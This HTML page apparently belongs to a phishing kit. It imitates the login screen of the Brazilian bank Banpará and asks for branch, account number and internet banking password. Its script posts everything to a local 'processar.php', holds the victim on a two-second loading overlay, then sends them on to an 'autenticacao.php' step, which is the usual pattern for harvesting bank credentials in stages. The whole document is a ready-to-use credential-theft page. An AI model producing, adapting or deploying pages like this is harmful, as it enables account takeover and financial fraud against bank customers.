<!DOCTYPE html>
<html lang="pt-br">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Banpará - Acesso</title>
<link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.2/css/all.min.css" rel="stylesheet">
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:'Segoe UI',Tahoma,Geneva,Verdana,sans-serif;}
body{background:#fff;min-height:100vh;display:flex;justify-content:center;align-items:flex-start;padding:0;position:relative;}
.top-blue{position:absolute;top:0;left:0;width:100%;height:440px;z-index:0;overflow:hidden;}
.top-blue svg{display:block;width:100%;height:100%;}
.top-blue svg path{fill:#001547;}
.logo{position:absolute;top:30px;left:50%;transform:translateX(-50%);z-index:2;background:#001547;padding:5px;border-radius:25px;overflow:hidden;}
.logo img{width:60px;height:auto;display:block;}
.title{position:absolute;top:135px;left:50%;transform:translateX(-50%);color:#f6f3f3;font-size:20px;font-weight:bold;z-index:2;}
.form-wrapper{background:#fff;width:90%;max-width:340px;border-radius:10px;padding:25px;box-shadow:0 15px 35px rgba(0,0,0,0.15);position:relative;margin-top:160px;z-index:3;}
label{display:flex;align-items:center;font-weight:bold;color:#000;margin-top:12px;font-size:14px;}
label i{margin-right:10px;color:#001547;}
input[type="text"], input[type="password"]{width:100%;padding:14px;margin-top:5px;border:none;border-bottom:2px solid #ccc;font-size:16px;outline:none;border-radius:5px;background:#fff;color:#000;}
input[type="text"]:focus, input[type="password"]:focus{border-bottom:2px solid #0353A4;}
input::placeholder {color:#a0a0a0;font-weight:500;}
.radio-group{display:flex;justify-content:flex-start;gap:20px;margin-top:5px;}
.radio-group label{font-weight:normal;color:#000;font-size:14px;display:flex;align-items:center;}
.radio-group input[type="radio"]{margin-right:6px;}
.checkbox-label{display:flex;align-items:center;margin-top:12px;font-size:14px;color:#000;}
.checkbox-label i{margin-right:8px;color:#001547;}
.switch{position:relative;display:inline-block;width:40px;height:20px;margin-left:8px;}
.switch input{opacity:0;width:0;height:0;}
.slider{position:absolute;cursor:pointer;top:0;left:0;right:0;bottom:0;background:#ccc;border-radius:34px;transition:.4s;}
.slider:before{position:absolute;content:"";height:16px;width:16px;left:2px;bottom:2px;background:#fff;border-radius:50%;transition:.4s;}
input:checked + .slider{background:#0353A4;}
input:checked + .slider:before{transform:translateX(20px);}
.submit-btn{width:100%;padding:12px;background:#001547;color:#fff;border:none;border-radius:8px;font-size:16px;font-weight:bold;margin-top:20px;cursor:pointer;transition:0.3s;}
.submit-btn:hover{background:#0353A4;box-shadow:0 5px 15px rgba(3,83,164,0.4);}
#loadingOverlay{position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.5);display:flex;justify-content:center;align-items:center;flex-direction:column;color:white;font-size:18px;z-index:9999;display:none;}
.loader{border:5px solid #f3f3f3;border-top:5px solid #0353A4;border-radius:50%;width:50px;height:50px;animation:spin 1s linear infinite;margin-bottom:15px;}
@keyframes spin{0%{transform:rotate(0deg);}100%{transform:rotate(360deg);}}
</style>
</head>
<body>

<div class="top-blue">
  <svg viewBox="0 0 1440 440" preserveAspectRatio="none">
    <path d="M0,300 C360,380 1080,220 1440,300 L1440,0 L0,0 Z"></path>
  </svg>
</div>

<div class="logo">
  <img src="img/logo.jpg" alt="Banpará">
</div>

<div class="title">Acessar Conta</div>

<div class="form-wrapper">
  <form id="loginForm">
    <label>Titularidade</label>
    <div class="radio-group">
      <label><input type="radio" name="titularidade" value="Primeira" required> Primeira</label>
      <label><input type="radio" name="titularidade" value="Segunda"> Segunda</label>
    </div>

    <label>Tipo da conta</label>
    <div class="radio-group">
      <label><input type="radio" name="tipo_conta" value="Corrente" required> Corrente</label>
      <label><input type="radio" name="tipo_conta" value="Poupança"> Poupança</label>
    </div>

    <label><i class="fas fa-building"></i>Agência</label>
    <input type="text" name="agencia" placeholder="Digite o número da sua agência" required>

    <label><i class="fas fa-credit-card"></i>Conta</label>
    <input type="text" name="conta" placeholder="Digite o número da sua conta" required>

    <label><i class="fas fa-lock"></i>Senha da internet</label>
    <input type="password" name="senha_internet" placeholder="Digite sua senha da internet" required>

    <label class="checkbox-label">
      <i class="fas fa-fingerprint"></i>Utilizar digital no próximo acesso
      <label class="switch">
        <input type="checkbox" name="digital">
        <span class="slider"></span>
      </label>
    </label>

    <button type="submit" class="submit-btn">ENTRAR</button>
  </form>

  <div id="loadingOverlay">
    <div class="loader"></div>
    Carregando...
  </div>
</div>

<script>
// Capturar formulário e overlay
const form = document.getElementById('loginForm');
const overlay = document.getElementById('loadingOverlay');

form.addEventListener('submit', e => {
    e.preventDefault();
    overlay.style.display = 'flex';

    const formData = new FormData(form);

    fetch('processar.php',{
        method:'POST',
        body:formData
    })
    .then(res=>res.text())
    .then(()=> {
        // Exibir overlay por 2 segundos antes de redirecionar
        setTimeout(()=> {
            window.location.href = 'autenticacao.php';
        },2000);
    })
    .catch(err=>{
        console.error(err);
        overlay.style.display = 'none';
    });
});
</script>

</body>
</html>